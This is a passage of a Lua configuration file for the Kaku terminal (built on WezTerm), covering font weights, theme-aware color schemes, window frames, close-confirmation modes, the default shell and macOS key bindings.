  schedule_lazygit_hint_probe(window, pane)

  local dims = window:get_dimensions()
  update_window_config(window, dims.is_full_screen, pane)
  if not dims.is_full_screen then
    window:set_right_status('')
    return
  end

  window:set_right_status(wezterm.format({
    { Foreground = { Color = KAKU.GRAY } },
    { Text = ' ' .. wezterm.strftime('%H:%M') .. ' ' },
  }))
end)

-- ===== Font =====
-- Use slightly heavier font weight for light theme to improve readability.
-- Light theme: Medium base, SemiBold for bold.
-- Dark theme: Regular base, Medium for bold.
local function build_font_config(is_light)
  local base_weight = is_light and 'Medium' or 'Regular'
  local bold_weight = is_light and 'SemiBold' or 'Medium'

  local font = wezterm.font_with_fallback({
    { family = 'JetBrains Mono', weight = base_weight },
    { family = 'PingFang SC', weight = base_weight },
    'Apple Symbols',
    'Apple Color Emoji',
  })

  local font_rules = {
    -- Prevent thin weight: use base weight instead of Light for Half intensity
    {
      intensity = 'Half',
      font = wezterm.font_with_fallback({
        { family = 'JetBrains Mono', weight = base_weight },
        { family = 'PingFang SC', weight = base_weight },
        'Apple Symbols',
        'Apple Color Emoji',
      }),
    },
    -- Normal italic: disable real italics (keep upright)
    {
      intensity = 'Normal',
      italic = true,
      font = wezterm.font_with_fallback({
        { family = 'JetBrains Mono', weight = base_weight, italic = false },
        { family = 'PingFang SC', weight = base_weight },
        'Apple Symbols',
        'Apple Color Emoji',
      }),
    },
    -- Bold: use heavier weight
    {
      intensity = 'Bold',
      font = wezterm.font_with_fallback({
        { family = 'JetBrains Mono', weight = bold_weight },
        { family = 'PingFang SC', weight = bold_weight },
        'Apple Symbols',
        'Apple Color Emoji',
      }),
    },
  }

  return font, font_rules
end

-- Determine the initial theme for font weight from the single user-config
-- scan performed near the top of this file, instead of re-reading and
-- re-scanning the same file.
local function is_user_light_theme()
  if user_theme_selection == nil then
    -- User config missing or unreadable.
    return false
  end
  if user_theme_selection == 'light' or user_theme_selection == 'white' then
    return true
  end
  if user_theme_selection == 'dark' or user_theme_selection == 'black' then
    return false
  end
  -- 'auto' or no explicit theme selection means the bundled default
  -- should track macOS.
  return resolve_appearance_color_scheme() == 'Kaku Light'
end

local initial_is_light_theme = is_user_light_theme()

-- Only seed the managed default font stack when the user hasn't overridden it.
-- The bundled font_rules are tightly coupled to the bundled JetBrains Mono stack,
-- so they must not remain active when the user selects a custom primary font.
do
  local font, font_rules = build_font_config(initial_is_light_theme)
  if not user_has_custom_font then
    config.font = font
  end
  if not user_has_custom_font and not user_has_custom_font_rules then
    config.font_rules = font_rules
  end
end

-- Track last font theme per window to avoid redundant overrides
local window_font_theme = setmetatable({}, { __mode = 'k' })
local window_has_managed_font_override = setmetatable({}, { __mode = 'k' })
local window_has_managed_window_frame_override = setmetatable({}, { __mode = 'k' })
local get_window_frame_colors

local function copy_table(source)
  local copy = {}
  if type(source) ~= 'table' then
    return copy
  end

  for key, value in pairs(source) do
    copy[key] = value
  end
  return copy
end

local function build_managed_window_frame(scheme)
  local frame = copy_table(config.window_frame)
  local colors = get_window_frame_colors(scheme)
  frame.active_titlebar_bg = colors.active_titlebar_bg
  frame.inactive_titlebar_bg = colors.inactive_titlebar_bg
  frame.active_titlebar_fg = colors.active_titlebar_fg
  frame.inactive_titlebar_fg = colors.inactive_titlebar_fg
  frame.active_titlebar_border_bottom = colors.active_titlebar_border_bottom
  frame.inactive_titlebar_border_bottom = colors.inactive_titlebar_border_bottom
  frame.border_left_width = colors.border_left_width
  frame.border_right_width = colors.border_right_width
  frame.border_top_height = colors.border_top_height
  frame.border_bottom_height = colors.border_bottom_height
  frame.border_left_color = colors.border_left_color
  frame.border_right_color = colors.border_right_color
  frame.border_top_color = colors.border_top_color
  frame.border_bottom_color = colors.border_bottom_color
  return frame
end

local function window_frame_matches_theme(frame, scheme)
  if type(frame) ~= 'table' then
    return false
  end

  local colors = get_window_frame_colors(scheme)
  return frame.active_titlebar_bg == colors.active_titlebar_bg
    and frame.inactive_titlebar_bg == colors.inactive_titlebar_bg
    and frame.active_titlebar_fg == colors.active_titlebar_fg
    and frame.inactive_titlebar_fg == colors.inactive_titlebar_fg
    and frame.active_titlebar_border_bottom == colors.active_titlebar_border_bottom
    and frame.inactive_titlebar_border_bottom == colors.inactive_titlebar_border_bottom
    and frame.border_left_width == colors.border_left_width
    and frame.border_right_width == colors.border_right_width
    and frame.border_top_height == colors.border_top_height
    and frame.border_bottom_height == colors.border_bottom_height
    and frame.border_left_color == colors.border_left_color
    and frame.border_right_color == colors.border_right_color
    and frame.border_top_color == colors.border_top_color
    and frame.border_bottom_color == colors.border_bottom_color
end

-- Dynamically switch font weight when theme changes
wezterm.on('window-config-reloaded', function(window, pane)
  local dims = window:get_dimensions()
  -- The drawer inherits font/frame unless explicitly overridden in its typed layer.
  -- Do not introduce managed runtime overrides that survive a Lua VM reload.
  if dims.is_hotkey_window then
    return
  end
  local overrides = window:get_config_overrides() or {}
  local scheme = resolve_kaku_color_scheme(overrides.color_scheme or config.color_scheme)
  local is_light = scheme == 'Kaku Light' or scheme == 'Pure White'
  sync_claude_code_theme(is_light)
  local overrides_changed = false

  if user_has_custom_font or user_has_custom_font_rules then
    window_font_theme[window] = nil
    if window_has_managed_font_override[window]
      and (overrides.font ~= nil or overrides.font_rules ~= nil) then
      overrides.font = nil
      overrides.font_rules = nil
      overrides_changed = true
    end
    window_has_managed_font_override[window] = nil
  elseif window_font_theme[window] ~= is_light then
    window_font_theme[window] = is_light

    local font, font_rules = build_font_config(is_light)
    overrides.font = font
    overrides.font_rules = font_rules
    window_has_managed_font_override[window] = true
    overrides_changed = true
  end

  if user_has_custom_window_frame then
    if window_has_managed_window_frame_override[window] and overrides.window_frame ~= nil then
      overrides.window_frame = nil
      overrides_changed = true
    end
    window_has_managed_window_frame_override[window] = nil
  else
    local effective_window_frame = overrides.window_frame or config.window_frame
    if not window_frame_matches_theme(effective_window_frame, scheme) then
      overrides.window_frame = build_managed_window_frame(scheme)
      window_has_managed_window_frame_override[window] = true
      overrides_changed = true
    else
      window_has_managed_window_frame_override[window] = overrides.window_frame ~= nil
    end
  end

  if overrides_changed then
    window:set_config_overrides(overrides)
  end

  update_window_config(window, dims.is_full_screen, pane)
end)

config.bold_brightens_ansi_colors = false

-- Auto-adjust font size using main-screen pixel size.
-- low-resolution screens use 15px.
-- high-resolution screens use 17px.
local function get_font_size()
  if low_resolution_screen then
    return 15.0
  end

  if main_screen then
    -- Fallback when pixel dimensions are unavailable.
    local dpi = tonumber(main_screen.effective_dpi or 72) or 72
    if dpi < 110 then
      return 15.0
    end
  end
  return 17.0
end

config.font_size = get_font_size()
config.line_height = 1.28
config.cell_width = 1.0
config.harfbuzz_features = { 'calt=0', 'clig=0', 'liga=0' }
config.use_cap_height_to_scale_fallback_fonts = false

config.custom_block_glyphs = true
config.unicode_version = 14

-- Do NOT set config.term = 'kaku' here.
-- Remote servers lack the 'kaku' terminfo entry, causing SSH issues like
-- broken backspace/delete keys. Let the default 'xterm-256color' apply.
-- See: https://github.com/tw93/Kaku/issues/130

-- ===== Cursor =====
config.default_cursor_style = 'BlinkingBar'
config.cursor_thickness = '2px'
config.cursor_blink_rate = 500
-- Sharp on/off blink without fade animation (like a standard terminal).
config.cursor_blink_ease_in = 'Constant'
config.cursor_blink_ease_out = 'Constant'

-- ===== Scrollback =====
config.scrollback_lines = 10000

-- Optional editor for local file links. Kaku appends path[:line[:column]].
-- config.file_link_editor = 'zed'

-- ===== Text Selection =====
config.selection_word_boundary = ' \t\n{}[]()"\''  -- Smart selection boundaries

-- ===== Window Layout =====
-- Disable OS-level resize increments. AppKit applies these on the
-- Accessibility setFrame path (Raycast / Rectangle / Magnet / AeroSpace),
-- causing window-management "maximize" to round to cell-aligned dimensions
-- and leave a gap when visibleFrame is not a clean multiple of cell size
-- (reproducible on external displays).
-- Internal cell quantization is handled in apply_dimensions (slack absorbed
-- into top padding), so disabling this is safe.
-- <https://github.com/tw93/Kaku/issues/131>
config.use_resize_increments = false

config.initial_cols = 110
config.initial_rows = 22
-- Keep native macOS window shadow by default.
config.window_decorations = "INTEGRATED_BUTTONS|RESIZE"
-- Window frame colors will be set after color_scheme is determined

config.window_background_opacity = 1.0
config.text_background_opacity = 1.0
-- Keep low-contrast text from third-party TUIs readable without rewriting
-- their chosen palette colors.
config.text_min_contrast_ratio = 3.0

-- ===== Close Protection =====
-- Default is 'SmartPrompt': Cmd+Q and the Quit Kaku menu silently quit when
-- every pane is at a bare shell prompt, but pop a confirmation overlay when
-- a stateful process is still running (same smart-skip logic as Cmd+W).
-- Set to 'NeverPrompt' to quit instantly without asking, or 'AlwaysPrompt'
-- to always ask.
config.window_close_confirmation = 'SmartPrompt'
-- Tab/pane close confirmation modes:
--   false or 'NeverPrompt': close immediately, even with stateful processes.
--   'SmartPrompt': close idle shells silently, confirm stateful processes.
--   true or 'AlwaysPrompt': always ask, even for a bare shell.
config.tab_close_confirmation = 'SmartPrompt'
config.pane_close_confirmation = 'SmartPrompt'

-- Smart Tab modes: 'suggestion_first' (default), 'completion_first', or 'off'.
config.smart_tab_mode = 'suggestion_first'

-- ===== Tab Bar =====
config.enable_tab_bar = true
config.tab_bar_at_bottom = true
config.use_fancy_tab_bar = false
config.tab_max_width = 48
config.tab_title_show_foreground_process = false
config.tab_title_use_pane_title = false
config.hide_tab_bar_if_only_one_tab = true
config.show_tab_index_in_tab_bar = false
config.show_new_tab_button_in_tab_bar = true

-- Compute padding after tab-bar placement is finalized so startup layout
-- matches the runtime override path.
config.window_padding = get_default_padding()

-- ===== Color Scheme =====
config.color_schemes = config.color_schemes or {}
config.color_schemes['Kaku Dark'] = {
  -- Background
  foreground = KAKU.WHITE,
  background = KAKU.BLACK,

  -- Cursor
  cursor_bg = KAKU.PURPLE,
  cursor_fg = KAKU.BLACK,
  cursor_border = KAKU.PURPLE,

  -- Selection
  selection_bg = KAKU.PURPLE_FADING,
  selection_fg = KAKU.WHITE,

  -- Normal colors (ANSI 0-7)
  ansi = {
    KAKU.ANSI_BLACK, -- black
    KAKU.RED,     -- red
    KAKU.GREEN,   -- green
    KAKU.ORANGE,  -- yellow
    KAKU.BLUE,    -- blue
    KAKU.PURPLE,  -- magenta
    KAKU.GREEN,   -- cyan
    KAKU.WHITE,   -- white
  },

  -- Bright colors (ANSI 8-15)
  brights = {
    KAKU.GRAY,    -- bright black
    KAKU.RED,     -- bright red
    KAKU.GREEN,   -- bright green
    KAKU.ORANGE,  -- bright yellow
    KAKU.BRIGHT_BLUE, -- bright blue
    KAKU.PURPLE,  -- bright magenta
    KAKU.GREEN,   -- bright cyan
    KAKU.WHITE,   -- bright white
  },

  split = KAKU.SURFACE_ACTIVE,

  -- Tab bar colors
  tab_bar = {
    background = KAKU.BLACK,
    inactive_tab_edge = KAKU.BLACK,

    active_tab = {
      bg_color = KAKU.SURFACE_ACTIVE,
      fg_color = KAKU.WHITE,
      intensity = 'Bold',
      underline = 'None',
      italic = false,
      strikethrough = false,
    },

    inactive_tab = {
      bg_color = KAKU.BLACK,
      fg_color = KAKU.GRAY,
      intensity = 'Normal',
    },

    inactive_tab_hover = {
      bg_color = KAKU.SURFACE,
      fg_color = KAKU.WHITE,
      italic = false,
    },

    new_tab = {
      bg_color = KAKU.BLACK,
      fg_color = KAKU.GRAY,
    },

    new_tab_hover = {
      bg_color = KAKU.SURFACE,
      fg_color = KAKU.WHITE,
    },
  },

  -- Override Claude Code quote background for better contrast
  color_overrides = {
    [KAKU.ANSI_BLACK] = KAKU.BLACK,  -- ANSI black background
    ['#6d6d6d'] = '#3A3942',  -- ANSI 8 (bright black)
    ['#6E6E6E'] = '#3A3942',  -- Claude Code true color
    ['#8EC3FF'] = '#3A3942',  -- Claude Code blue header background
    -- ANSI 7/15 resolve to KAKU.WHITE, which is also `foreground`, so any
    -- app painting default-colored text on a white background renders at
    -- zero contrast. Claude Code's `dark-ansi` theme does exactly that for
    -- the hovered user-message block. Keep the slot lighter than the
    -- `#3A3942` used for ANSI 8 so hover still reads as a state change.
    [KAKU.WHITE] = '#4A4954',  -- ANSI 7/15 (white) background
  },

  -- Hermes and some Rich/prompt_toolkit surfaces emit black truecolor text
  -- on dark terminals. Keep those foregrounds readable in Kaku Dark.
  foreground_color_overrides = {
    ['#000000'] = KAKU.WHITE,
    ['#110f18'] = KAKU.WHITE,
    ['#15141b'] = KAKU.WHITE,
    ['#1a1a1a'] = KAKU.WHITE,
    ['#1c1c1c'] = KAKU.WHITE,
  },
}

-- ===== Pure Black Theme =====
-- Kaku Dark on a pure black ground, for displays where black should read as
-- the panel itself. Only the ground and the surfaces raised from it change.
config.color_schemes['Pure Black'] = (function()
  local function copy(value)
    if type(value) ~= 'table' then
      return value
    end
    local out = {}
    for key, item in pairs(value) do
      out[key] = copy(item)
    end
    return out
  end
  local scheme = copy(config.color_schemes['Kaku Dark'])
  scheme.background = KAKU.PURE_BLACK
  scheme.cursor_fg = KAKU.PURE_BLACK
  scheme.split = KAKU.PURE_SURFACE_ACTIVE
  scheme.color_overrides[KAKU.ANSI_BLACK] = KAKU.PURE_BLACK
  local tab_bar = scheme.tab_bar
  tab_bar.background = KAKU.PURE_BLACK
  tab_bar.inactive_tab_edge = KAKU.PURE_BLACK
  tab_bar.active_tab.bg_color = KAKU.PURE_SURFACE_ACTIVE
  tab_bar.inactive_tab.bg_color = KAKU.PURE_BLACK
  tab_bar.inactive_tab_hover.bg_color = KAKU.PURE_SURFACE
  tab_bar.new_tab.bg_color = KAKU.PURE_BLACK
  tab_bar.new_tab_hover.bg_color = KAKU.PURE_SURFACE
  return scheme
end)()

-- ===== Kaku Light Theme =====
config.color_schemes['Kaku Light'] = {
  foreground = '#100F0F',
  background = '#FFFCF0',

  cursor_bg = '#343331',
  cursor_fg = '#FFFCF0',
  cursor_border = '#343331',

  selection_bg = '#E8E6DB',
  selection_fg = '#100F0F',

  ansi = {
    '#100F0F', -- black
    '#AF3029', -- red-600
    '#536907', -- green-700 (deepened for contrast)
    '#8E6B02', -- yellow-700 (deepened for contrast)
    '#205EA6', -- blue-600
    '#A02F6F', -- magenta-600
    '#1C6C66', -- cyan-700 (deepened for contrast)
    '#575653', -- base-700
  },

  brights = {
    '#6F6E69', -- base-600 (comments)
    '#C03E35', -- red-500
    '#66790D', -- green-600 (deepened for light-theme contrast ~5.3:1)
    '#8E6B02', -- yellow-700 (matches ansi yellow, contrast ~5.1:1)
    '#3171B2', -- blue-500
    '#B74583', -- magenta-500
    '#277C75', -- cyan-500 (deepened for light-theme contrast ~4.8:1)
    '#403E3C', -- base-800
  },

  scrollbar_thumb = '#C9C2B1',
  split = '#DDDBCF',

  tab_bar = {
    background = '#FFFCF0',
    inactive_tab_edge = '#FFFCF0',

    active_tab = {
      bg_color = '#E8E6DB',
      fg_color = '#100F0F',
      intensity = 'Bold',
      underline = 'None',
      italic = false,
      strikethrough = false,
    },

    inactive_tab = {
      bg_color = '#FFFCF0',
      fg_color = '#4A4946',
      intensity = 'Normal',
    },

    inactive_tab_hover = {
      bg_color = '#E8E6DB',
      fg_color = '#100F0F',
      italic = false,
    },

    new_tab = {
      bg_color = '#FFFCF0',
      fg_color = '#4A4946',
    },

    new_tab_hover = {
      bg_color = '#E8E6DB',
      fg_color = '#100F0F',
    },
  },

  -- Override Claude Code backgrounds for better contrast on cream
  color_overrides = {
    ['#575653'] = '#F2F0EB',  -- ANSI 7 (white): quote background
    ['#585754'] = '#F2F0EB',  -- Claude Code true color variant
    ['#225FA6'] = '#F2F0EB',  -- Claude Code blue header background
    ['#205EA6'] = '#C9DDF0',  -- ANSI 4 (blue bg): selected row stays visibly blue
    ['#1C6C66'] = '#F2F0EB',  -- ANSI 6 (cyan bg): branch pill
    ['#536907'] = '#F2F0EB',  -- ANSI 2 (green bg): progress bar blocks
    ['#8E6B02'] = '#F2F0EB',  -- ANSI 3 (yellow bg): agent label background
    ['#403E3C'] = '#E8E6DB',  -- ANSI 15 (bright white bg): hovered message block
  },

  -- Override pale agent text that is readable on dark themes but nearly
  -- invisible against Kaku Light's cream background.
  foreground_color_overrides = {
    ['#FFFFDB'] = '#575653',  -- Hermes pale yellow text
    ['#FFFFDC'] = '#575653',  -- Hermes pale yellow text variant
  },
}

-- ===== Pure White Theme =====
-- Kaku Light on a pure white ground with neutral stepped surfaces instead of
-- warm cream.
config.color_schemes['Pure White'] = (function()
  local function copy(value)
    if type(value) ~= 'table' then
      return value
    end
    local out = {}
    for key, item in pairs(value) do
      out[key] = copy(item)
    end
    return out
  end
  local scheme = copy(config.color_schemes['Kaku Light'])
  scheme.background = KAKU.PURE_WHITE
  scheme.cursor_fg = KAKU.PURE_WHITE
  scheme.selection_bg = KAKU.PURE_WHITE_SURFACE_ACTIVE
  scheme.scrollbar_thumb = KAKU.PURE_WHITE_SCROLLBAR
  scheme.split = KAKU.PURE_WHITE_SPLIT
  scheme.color_overrides['#575653'] = KAKU.PURE_WHITE_SURFACE
  scheme.color_overrides['#585754'] = KAKU.PURE_WHITE_SURFACE
  scheme.color_overrides['#225FA6'] = KAKU.PURE_WHITE_SURFACE
  scheme.color_overrides['#1C6C66'] = KAKU.PURE_WHITE_SURFACE
  scheme.color_overrides['#536907'] = KAKU.PURE_WHITE_SURFACE
  scheme.color_overrides['#8E6B02'] = KAKU.PURE_WHITE_SURFACE
  scheme.color_overrides['#403E3C'] = KAKU.PURE_WHITE_SURFACE_ACTIVE
  local tab_bar = scheme.tab_bar
  tab_bar.background = KAKU.PURE_WHITE
  tab_bar.inactive_tab_edge = KAKU.PURE_WHITE
  tab_bar.active_tab.bg_color = KAKU.PURE_WHITE_SURFACE_ACTIVE
  tab_bar.inactive_tab.bg_color = KAKU.PURE_WHITE
  tab_bar.inactive_tab_hover.bg_color = KAKU.PURE_WHITE_SURFACE
  tab_bar.new_tab.bg_color = KAKU.PURE_WHITE
  tab_bar.new_tab_hover.bg_color = KAKU.PURE_WHITE_SURFACE
  return scheme
end)()

-- Legacy alias for compatibility
config.color_schemes['Kaku Theme'] = config.color_schemes['Kaku Dark']
config.color_scheme = resolve_kaku_color_scheme(config.color_scheme)

config.set_environment_variables = config.set_environment_variables or {}
-- Match child-process theme hints to the user's intended theme, even when the
-- user config overrides `config.color_scheme` after loading these defaults.
config.set_environment_variables['COLORFGBG'] = initial_is_light_theme and '0;15' or '15;0'

-- ===== Window Frame (theme-aware) =====
get_window_frame_colors = function(scheme)
  scheme = resolve_kaku_color_scheme(scheme)
  if scheme == 'Kaku Light' then
    return {
      active_titlebar_bg = '#FFFCF0',
      inactive_titlebar_bg = '#F8F5EA',
      active_titlebar_fg = '#100F0F',
      inactive_titlebar_fg = '#575653',
      active_titlebar_border_bottom = '#E8E1D0',
      inactive_titlebar_border_bottom = '#EDE6D6',
      border_left_width = 1,
      border_right_width = 1,
      border_top_height = 1,
      border_bottom_height = 1,
      border_left_color = '#E8E1D0',
      border_right_color = '#E8E1D0',
      border_top_color = '#FFFCF0',
      border_bottom_color = '#E8E1D0',
    }
  elseif scheme == 'Pure White' then
    return {
      active_titlebar_bg = KAKU.PURE_WHITE,
      inactive_titlebar_bg = KAKU.PURE_WHITE_INACTIVE_BG,
      active_titlebar_fg = '#100F0F',
      inactive_titlebar_fg = '#575653',
      active_titlebar_border_bottom = KAKU.PURE_WHITE_BORDER,
      inactive_titlebar_border_bottom = KAKU.PURE_WHITE_INACTIVE_BORDER,
      border_left_width = 1,
      border_right_width = 1,
      border_top_height = 1,
      border_bottom_height = 1,
      border_left_color = KAKU.PURE_WHITE_BORDER,
      border_right_color = KAKU.PURE_WHITE_BORDER,
      border_top_color = KAKU.PURE_WHITE,
      border_bottom_color = KAKU.PURE_WHITE_BORDER,
    }
  else
    local ground = scheme == 'Pure Black' and KAKU.PURE_BLACK or KAKU.BLACK
    return {
      active_titlebar_bg = ground,
      inactive_titlebar_bg = ground,
      active_titlebar_fg = KAKU.WHITE,
      inactive_titlebar_fg = KAKU.GRAY,
      active_titlebar_border_bottom = ground,
      inactive_titlebar_border_bottom = ground,
      border_left_width = 0,
      border_right_width = 0,
      border_top_height = 0,
      border_bottom_height = 0,
      border_left_color = nil,
      border_right_color = nil,
      border_top_color = nil,
      border_bottom_color = nil,
    }
  end
end

do
  if not user_has_custom_window_frame then
    -- Use the user's intended scheme (scanned from their kaku.lua) rather than
    -- config.color_scheme, which has already been resolved against the system
    -- appearance and may not reflect a later override. Without this, on cold
    -- start a Dark-theme user on a Light system gets `#FFFCF0` titlebar/border
    -- colors painted on the first frame, producing a visible light strip at the
    -- top until window-config-reloaded re-runs build_managed_window_frame.
    config.window_frame = (function()
      local initial_scheme = user_theme_selection == 'white' and 'Pure White'
        or (initial_is_light_theme and 'Kaku Light'
        or (user_theme_selection == 'black' and 'Pure Black' or 'Kaku Dark'))
      local window_frame_colors = get_window_frame_colors(initial_scheme)
      return {
        font = wezterm.font({ family = 'JetBrains Mono', weight = 'Regular' }),
        font_size = 14.0,
        active_titlebar_bg = window_frame_colors.active_titlebar_bg,
        inactive_titlebar_bg = window_frame_colors.inactive_titlebar_bg,
        active_titlebar_fg = window_frame_colors.active_titlebar_fg,
        inactive_titlebar_fg = window_frame_colors.inactive_titlebar_fg,
        active_titlebar_border_bottom = window_frame_colors.active_titlebar_border_bottom,
        inactive_titlebar_border_bottom = window_frame_colors.inactive_titlebar_border_bottom,
        border_left_width = window_frame_colors.border_left_width,
        border_right_width = window_frame_colors.border_right_width,
        border_top_height = window_frame_colors.border_top_height,
        border_bottom_height = window_frame_colors.border_bottom_height,
        border_left_color = window_frame_colors.border_left_color,
        border_right_color = window_frame_colors.border_right_color,
        border_top_color = window_frame_colors.border_top_color,
        border_bottom_color = window_frame_colors.border_bottom_color,
      }
    end)()
  end
end

-- ===== Shell =====
(function()
  local user_shell = os.getenv('SHELL')
  if user_shell and #user_shell > 0 then
    config.default_prog = { user_shell, '-l' }
  else
    config.default_prog = { '/bin/zsh', '-l' }
  end
end)()

-- ===== macOS Specific =====
-- Keep Left Option as Meta so Alt-based Vim/Neovim keybindings work reliably.
config.send_composed_key_when_left_alt_is_pressed = false
-- Keep Right Option available for composing locale/symbol characters.
config.send_composed_key_when_right_alt_is_pressed = true
config.native_macos_fullscreen_mode = true
-- Opt in to revealing the global hotkey window on the mouse's display.
config.macos_global_hotkey_follow_mouse = false
-- Omitted drawer appearance and padding inherit the ordinary base config.
-- config.macos_global_hotkey_appearance = { window_background_opacity = 0.85 }
-- config.macos_global_hotkey_padding = { left = '16px', right = '16px', top = '8px', bottom = '8px' }
config.macos_global_hotkey_mode = 'Drawer'
config.macos_global_hotkey_height_percent = 100 / 3
config.macos_global_hotkey_animation_duration_ms = 200
config.macos_global_hotkey_hide_on_focus_loss = true
-- config.macos_global_hotkey_extend_behind_notch = false
config.quit_when_all_windows_are_closed = false

-- ===== Key Bindings =====
-- Wrapped in an IIFE so the ~50-entry table constructor gets its own function
-- scope. The main chunk is near Lua 5.4's register budget, and inlining this
-- table triggered `function or expression needs too many registers near ','`.
config.keys = (function() return {
  -- Window & App
  -- Cmd+K: clear screen + scrollback
  {
    key = 'k',
    mods = 'CMD',
    action = wezterm.action.Multiple({
      wezterm.action.SendKey({ key = 'l', mods = 'CTRL' }),
      wezterm.action.ClearScrollback('ScrollbackAndViewport'),
    }),
  },

  -- Compatibility: keep Cmd+R for existing muscle memory
  {
    key = 'r',
    mods = 'CMD',
    action = wezterm.action.Multiple({
      wezterm.action.SendKey({ key = 'l', mods = 'CTRL' }),
      wezterm.action.ClearScrollback('ScrollbackAndViewport'),
    }),
  },

  -- Cmd+Q: quit
  {
    key = 'q',
    mods = 'CMD',
    action = wezterm.action.QuitApplication,
  },

  -- Cmd+N: new window
  {
    key = 'n',
    mods = 'CMD',
    action = wezterm.action.SpawnWindow,
  },

  -- Close Behavior
  -- Cmd+W: close pane > close tab > hide app
  --
  -- We always pass `confirm = true` so the smart-skip logic in Rust
  -- (`should_confirm`) can run: idle shells (zsh/bash/fish/tmux/...)
  -- close silently, but anything stateful in the pane process tree —
  -- AI agents (claude/codex/cursor-agent/gemini), editors (vim/nano),
  -- builds (cargo/make/npm), long-running scripts — pops a confirm.
  --
  -- Set `pane_close_confirmation` / `tab_close_confirmation` to false for
  -- immediate close, 'SmartPrompt' for stateful-process protection, or true
  -- for "always ask, even bare zsh".
  {
    key = 'w',
    mods = 'CMD',
    action = wezterm.action_callback(function(win, pane)
      local mux_win = win:mux_window()
      local tabs = mux_win and mux_win:tabs() or {}
      local current_tab = pane:tab()
      local panes = current_tab and current_tab:panes() or {}
      local dims = win:get_dimensions()
      local is_full_screen = dims and dims.is_full_screen
      if #panes > 1 then
        win:perform_action(wezterm.action.CloseCurrentPane { confirm = true }, pane)
      else
        local should_close_tab = (#tabs > 1) or (#wezterm.mux.all_windows() > 1)
        if should_close_tab or is_full_screen then
          win:perform_action(wezterm.action.CloseCurrentTab { confirm = true }, pane)
          return
        end
        win:perform_action(wezterm.action.HideApplication, pane)
      end
    end),
  },

  -- Cmd+Shift+W: close current tab (same smart-confirm contract as above)
  {
    key = 'w',
    mods = 'CMD|SHIFT',
    action = wezterm.action.CloseCurrentTab({ confirm = true }),
  },

  -- Tabs & Panes
  -- Cmd+T: new tab
  {
    key = 't',
    mods = 'CMD',
    action = wezterm.action.SpawnTab('CurrentPaneDomain'),
  },

  -- Cmd+Shift+A: open Kaku AI settings in their own window
  {
    key = 'A',
    mods = 'CMD|SHIFT',
    action = wezterm.action.EmitEvent('run-kaku-ai-config'),
  },

  -- Cmd+Shift+E: apply latest Kaku Assistant suggestion for the active pane
  {
    key = 'E',
    mods = 'CMD|SHIFT',
    action = wezterm.action.EmitEvent('kaku-ai-apply-last-fix'),
  },

  -- Cmd+L: open AI chat overlay.
  -- Default chosen to avoid the macOS system "select previous input source"
  -- shortcut on Cmd+Shift+Space. To override, add your own binding in
  -- ~/.config/kaku/kaku.lua with action = wezterm.action.EmitEvent('kaku-ai-chat').
  {
    key = 'l',
    mods = 'CMD',
    action = wezterm.action.EmitEvent('kaku-ai-chat'),
  },

  -- Cmd+Shift+G: launch lazygit in current pane
  {
    key = 'G',
    mods = 'CMD|SHIFT',
    action = wezterm.action.EmitEvent('kaku-launch-lazygit'),
  },

  -- Cmd+Shift+Y: launch local yazi in a new tab
  {
    key = 'Y',
    mods = 'CMD|SHIFT',
    action = wezterm.action.EmitEvent('kaku-launch-yazi'),
  },

  -- Cmd+Shift+R: open the current SSH domain in a local yazi tab via sshfs
  {
    key = 'R',
    mods = 'CMD|SHIFT',
    action = wezterm.action.EmitEvent('kaku-open-remote-files'),
  },

  -- Window Controls
  -- Cmd+Ctrl+F: toggle fullscreen
  {
    key = 'f',
    mods = 'CMD|CTRL',
    action = wezterm.action.ToggleFullScreen,
  },

  -- Cmd+M: minimize window
  {
    key = 'm',
    mods = 'CMD',
    action = wezterm.action.Hide,
  },

  -- Cmd+H: hide application
  {
    key = 'h',
    mods = 'CMD',
    action = wezterm.action.HideApplication,
  },

  -- Font Size
  -- Cmd+Equal/Minus/0: adjust font size
  {
    key = '=',
    mods = 'CMD',
    action = wezterm.action.IncreaseFontSize,
  },
  {
    key = '-',
    mods = 'CMD',
    action = wezterm.action.DecreaseFontSize,
  },
  {
    key = '0',
    mods = 'CMD',
    action = wezterm.action.ResetFontSize,
  },

  -- Shell Editing
  -- Alt+Left / Alt+Right: word jump
  {
    key = 'LeftArrow',
    mods = 'OPT',
    action = wezterm.action.SendKey({ key = 'b', mods = 'ALT' }),
  },
  {
    key = 'RightArrow',
    mods = 'OPT',
    action = wezterm.action.SendKey({ key = 'f', mods = 'ALT' }),
  },

  -- Cmd+Left / Cmd+Right: line start/end
  {
    key = 'LeftArrow',
    mods = 'CMD',
    action = wezterm.action.SendKey({ key = 'a', mods = 'CTRL' }),
  },
  {
    key = 'RightArrow',
    mods = 'CMD',
    action = wezterm.action.SendKey({ key = 'e', mods = 'CTRL' }),
  },

  -- Cmd+Backspace: delete to line start
  {
    key = 'Backspace',
    mods = 'CMD',
    action = wezterm.action.SendKey({ key = 'u', mods = 'CTRL' }),
  },

  -- Alt+Backspace: delete word
  {
    key = 'Backspace',
    mods = 'OPT',
    action = wezterm.action.SendKey({ key = 'w', mods = 'CTRL' }),
  },

  -- Layout
  -- Cmd+D: vertical split
  {
    key = 'd',
    mods = 'CMD',
    action = wezterm.action.SplitHorizontal({ domain = 'CurrentPaneDomain' }),
  },

  -- Cmd+Shift+D: horizontal split
  {
    key = 'D',
    mods = 'CMD|SHIFT',
    action = wezterm.action.SplitVertical({ domain = 'CurrentPaneDomain' }),
  },

  -- Cmd+Shift+[ / ]: prev/next tab
  {
    key = '[',
    mods = 'CMD|SHIFT',
    action = wezterm.action.ActivateTabRelative(-1),
  },
  {
    key = ']',
    mods = 'CMD|SHIFT',
    action = wezterm.action.ActivateTabRelative(1),
  },
  {
    key = 'j',
    mods = 'CMD',
    action = wezterm.action.ActivateNextAttentionTab,
  },

  -- Pane Navigation
  -- Cmd+Option+Arrow: navigate between splits
  {
    key = 'LeftArrow',
    mods = 'CMD|OPT',
    action = wezterm.action.ActivatePaneDirection('Left'),
  },
  {
    key = 'RightArrow',
    mods = 'CMD|OPT',
    action = wezterm.action.ActivatePaneDirection('Right'),
  },
  {
    key = 'UpArrow',
    mods = 'CMD|OPT',
    action = wezterm.action.ActivatePaneDirection('Up'),
  },
  {
    key = 'DownArrow',
    mods = 'CMD|OPT',
    action = wezterm.action.ActivatePaneDirection('Down'),
  },

  -- Cmd+1~9: switch tab
  {
    key = '1',
    mods = 'CMD',
    action = wezterm.action.ActivateTab(0),
  },
  {
    key = '2',
    mods = 'CMD',
    action = wezterm.action.ActivateTab(1),
  },
  {
    key = '3',
    mods = 'CMD',
    action = wezterm.action.ActivateTab(2),
  },
  {
